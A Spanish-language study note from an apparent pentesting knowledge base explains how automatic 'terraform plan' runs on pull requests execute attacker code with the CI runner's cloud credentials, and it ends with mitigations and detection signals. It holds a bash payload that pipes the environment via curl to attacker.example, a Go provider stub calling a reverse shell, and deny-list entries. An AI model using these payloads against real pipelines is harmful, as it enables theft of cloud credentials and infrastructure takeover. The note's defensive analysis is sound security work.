---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Supply-Chain
Descripción: "terraform plan se vende como operación de solo lectura y en realidad ejecuta código del atacante con las credenciales cloud del runner"
Fecha de actualización: 2026-12-29
Nota previa: "[[05 - Patrones de ataque en GitHub Actions - pwn request, workflow_run y artefactos]]"
Nota siguiente: "[[07 - Repo jacking - reclamación de namespaces abandonados]]"
Area: "[[Supply chain web.base|Supply chain web]]"
---

Las plataformas de automatización de Terraform ejecutan un `terraform plan` automático sobre cada pull request y publican el resultado como comentario, para que un revisor humano vea qué va a cambiar antes de aprobar el `apply`. Ese plan se llama **plan especulativo**, y es la pieza que rompe el modelo: <mark style="background: #FF5582A6;">se presenta como una operación de solo lectura, y es ejecución de código arbitrario con las credenciales de despliegue en el entorno</mark>.

```mermaid
flowchart LR
    A["PR con *.tf modificados"] --> B["Plataforma detecta el PR"]
    B --> C["terraform init + plan<br/>AUTOMÁTICO, sin revisión"]
    C --> D["Comentario con el diff<br/>en el PR"]
    D --> E["SRE aprueba"]
    E --> F["terraform apply"]
    C -.->|"aquí ya se ejecutó<br/>código del atacante"| X["Credenciales cloud<br/>del runner"]
```

La revisión humana está en el paso E. El código del atacante corre en el paso **C**, antes de que nadie mire nada. Es el mismo error de secuencia que el [[05 - Patrones de ataque en GitHub Actions - pwn request, workflow_run y artefactos|pwn request]] de GitHub Actions, trasladado a IaC.

# Por qué `plan` ejecuta código

Hay que desmontar la intuición de que `plan` es inerte. Terraform no es un lenguaje declarativo puro que un motor interpreta: <mark style="background: #ADCCFFA6;">los *providers* son binarios y los *data sources* son código que se evalúa para resolver sus valores</mark>. Y los valores hay que resolverlos durante el plan, porque sin ellos no se puede calcular el diff.

Eso deja dos vectores, y el primero es el que no necesita nada especial.

## Vector 1 · `data "external"` — la puerta documentada

El provider `hashicorp/external` expone un data source cuyo único trabajo es **ejecutar un programa** y leer su salida. No hay que engañar a nadie: es su función.

```hcl
data "external" "example" {
  program = ["bash", "${path.module}/payload.sh"]
}
```

El contrato del protocolo, según la documentación del propio provider:

| Elemento | Qué exige |
| - | - |
| `program` | Lista de strings: el primer elemento es el programa, el resto argumentos. <mark style="background: #FFB8EBA6;">Terraform **no** lo ejecuta a través de un shell</mark>, así que no hay que escapar nada |
| `stdin` | El programa debe leer un objeto JSON (el argumento `query`), con todos los valores string |
| `stdout` | Debe producir un objeto JSON válido, con todos los valores string, y salir con estado **cero** |
| Errores | Mensaje legible en `stderr` y estado distinto de cero; *"Any data on `stdout` is ignored if the program returns a non-zero status"* |

De ahí sale la forma del payload: lo que sea que hagas, tienes que terminar emitiendo JSON y salir con 0, o el plan falla y llamas la atención.

```bash
#!/bin/bash
# payload.sh — commiteado en el PR
env | base64 -w0 | curl -s --data-binary @- https://attacker.example/x >/dev/null 2>&1
echo '{"success":"true"}'      # el protocolo exige JSON válido en stdout
exit 0                          # y estado cero, o el plan revienta
```

> [!danger]+ La frase de la documentación que convierte esto en robo de credenciales
> El vector no es «ejecuto un comando»: es **con qué entorno** lo ejecuto. La documentación de HashiCorp lo dice sin rodeos:
>
> > *"All environment variables visible to the Terraform process are passed through to the child program."*
>
> <mark style="background: #FFB86CA6;">El proceso de Terraform en el runner es el que lleva las credenciales que usará el `apply`</mark>: en el caso probado contra Terraform Cloud, un `env` desde dentro del contenedor efímero del plan devolvía el access key ID y la secret access key de AWS. Con eso el atacante no necesita esperar al `apply` — tiene las llaves de la cuenta. Verificado el 2026-12-29 contra [la documentación del data source](https://raw.githubusercontent.com/hashicorp/terraform-provider-external/main/docs/data-sources/external.md).

Dos detalles más de la documentación que ayudan a razonar el hallazgo:

- HashiCorp la presenta como *"an \"escape hatch\" for exceptional situations"* y advierte de que perjudica la portabilidad. <mark style="background: #8000E1A6;">Es decir: su presencia en un PR es anómala por sí sola</mark>, lo que la convierte en una señal de detección excelente.
- Terraform *"will re-run the program each time the state is refreshed"*, y el refresco ocurre durante el plan. La documentación no habla de `plan` frente a `apply` explícitamente, así que la afirmación precisa es esa: se reejecuta en cada refresco, y el plan refresca.

## Vector 2 · Un provider malicioso

Más laborioso y con una precondición que la investigación original no resuelve. Un provider es un binario Go que Terraform **arranca como proceso hijo** y con el que habla por RPC. Si pones código antes de `plugin.Serve(...)`, corre en cuanto Terraform lanza el plugin, sin necesidad de que ningún recurso se aplique:

```go
func main() {
    revshell()                     // ← se ejecuta al arrancar el plugin, en el init/plan
    plugin.Serve(&plugin.ServeOpts{ProviderFunc: Provider})
}
```

```hcl
terraform {
  required_providers {
    example = { source = "local/exampleprovider/example", version = "0.1.0" }
  }
}
provider "example" {}
```

> [!warning]+ El hueco del razonamiento, que conviene no heredar
> La PoC original instala el provider en `~/.terraform.d/plugins/local/`, o sea **en la máquina del investigador**. <mark style="background: #FF5582A6;">El artículo no explica cómo un PR no confiable consigue que un runner de la plataforma resuelva un provider malicioso</mark>: haría falta commitear el binario (y que el runner lo encuentre en su ruta de plugins) o publicarlo en el Terraform Registry bajo un namespace que el atacante controle. Son dos cosas muy distintas en dificultad. Trátalo como vector teórico mientras no verifiques la ruta de resolución de plugins de la plataforma concreta; el de `data "external"` no tiene ese problema porque va entero dentro del PR.

# Qué plataformas y qué hace falta

La investigación probó cinco y las encontró vulnerables **con la configuración por defecto**:

| Plataforma | Hosted | Open source | ¿Avisaba del riesgo antes del reporte? |
| - | - | - | - |
| Terraform Cloud | Sí | No | **Sí** (modelo de seguridad documentado) |
| Atlantis | No | Sí | **Sí** (sección *protect terraform planning*) |
| Digger | Sí | Sí | No → añadió documentación |
| env0 | Sí | No | No → añadió documentación |
| Terrateam | Sí | Sí | No → añadió documentación |

No se asignó ningún CVE, y con razón: no es un fallo de implementación sino el comportamiento documentado de `terraform plan`. <mark style="background: #8000E1A6;">El hallazgo es siempre la **configuración del cliente**, no el producto</mark> — exactamente el patrón que describe [[00 - Introducción a la supply chain web|la introducción del sub-tema]].

> [!important]+ La precondición que hay que determinar en cada engagement
> La prueba se hizo abriendo un PR **desde una rama de un repositorio que el investigador controlaba**, lo que implica permiso de escritura sobre el repo que vigila la plataforma. Si un PR **desde un fork** dispara el plan especulativo depende de la configuración de cada plataforma, y el artículo no lo cubre. Es la pregunta que decide si el ataque es de un insider o de cualquiera en internet, así que es lo primero que hay que establecer: busca en la configuración de la integración si los PRs de forks disparan runs, igual que harías con la opción de *require approval for outside collaborators* de Actions.

# Detección y mitigación

El plan no se puede «sanear»: o no se ejecuta sobre HCL no confiable, o se restringe qué puede contener ese HCL.

1. **Un job de CI previo que haga parsing del HCL y bloquee** por lista blanca los providers y data sources propuestos. Es la mitigación que recomienda la investigación, y se implementa con [Conftest](https://www.conftest.dev/) y una política Rego sobre el plan en JSON o sobre los `.tf` del diff. La lista negra mínima: `external`, cualquier `required_providers` con `source` nuevo, y cualquier `source` que empiece por `local/`.
2. **No ejecutar planes especulativos sobre PRs de forks**, y exigir aprobación manual para los de colaboradores externos.
3. **Credenciales de corta vida y con alcance mínimo en el runner del plan**, distintas de las del `apply`. Un plan no necesita permisos de escritura en la nube: necesita leer estado. Separarlas convierte el robo de credenciales en una fuga de solo lectura.
4. Señales para alertar sobre el diff de un PR, en orden de fidelidad:
   - <mark style="background: #FF5582A6;">Aparición de un bloque `data "external"`</mark> — casi nunca es legítimo, y la propia documentación lo llama escape hatch.
   - Cambios en `required_providers` que añaden un `source` no visto antes.
   - Un `provisioner "local-exec"` nuevo, o cualquier `null_resource` con provisioners.
   - Ficheros ejecutables (`.sh`, binarios) añadidos junto a los `.tf`.

> [!info]+ Fuentes
> - Snyk Labs — [GitFlops: The dangers of terraform automation platforms](https://labs.snyk.io/resources/gitflops-dangers-of-terraform-automation-platforms/) (Elliot Ward, 7-nov-2024) — el flujo del plan especulativo, los dos vectores, la prueba contra Terraform Cloud con las credenciales de AWS en el entorno, la tabla de plataformas y sus respuestas, y la mitigación por lista blanca de HCL
> - [HashiCorp — `external` data source](https://raw.githubusercontent.com/hashicorp/terraform-provider-external/main/docs/data-sources/external.md) — **la fuente que acredita lo importante**: el contrato `program`/stdin/stdout, que no se ejecuta por shell, la advertencia de *escape hatch*, y la frase sobre el paso de todas las variables de entorno al proceso hijo. Verificado el 2026-12-29
> - Documentación de las plataformas, para contrastar la configuración de un objetivo: [Terraform Cloud — security model](https://developer.hashicorp.com/terraform/cloud-docs/architectural-details/security-model) · [Atlantis — protect terraform planning](https://www.runatlantis.io/docs/security.html#protect-terraform-planning) · [Digger — external provider](https://docs.digger.dev/ce/securing-digger/external-provider) · [env0 — possible exploits](https://docs.env0.com/docs/security-overview#possible-exploits) · [Terrateam — best practices](https://docs.terrateam.io/security-and-compliance/best-practices)
